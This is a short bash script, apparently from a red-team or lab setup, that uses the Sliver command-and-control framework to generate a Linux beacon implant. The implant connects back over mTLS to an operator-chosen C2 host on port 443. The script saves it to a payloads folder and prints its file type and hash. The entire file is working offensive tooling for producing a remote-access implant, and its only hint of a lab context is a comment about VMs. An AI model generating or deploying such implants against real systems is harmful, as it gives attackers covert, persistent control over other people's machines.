#!/usr/bin/env bash
# generate a linux ELF beacon from sliver in WSL
set -euo pipefail
C2_HOST="${C2_HOST:?C2_HOST required (host LAN IP reachable from VMs)}"
OUT="$(dirname "$0")/../../payloads/beacon.elf"
mkdir -p "$(dirname "$OUT")"

sliver-server generate beacon \
  --mtls "$C2_HOST:443" \
  --os linux \
  --arch amd64 \
  --jitter 30 \
  --seconds 60 \
  --save "$OUT"

echo "[+] beacon: $OUT"
file "$OUT"
sha256sum "$OUT"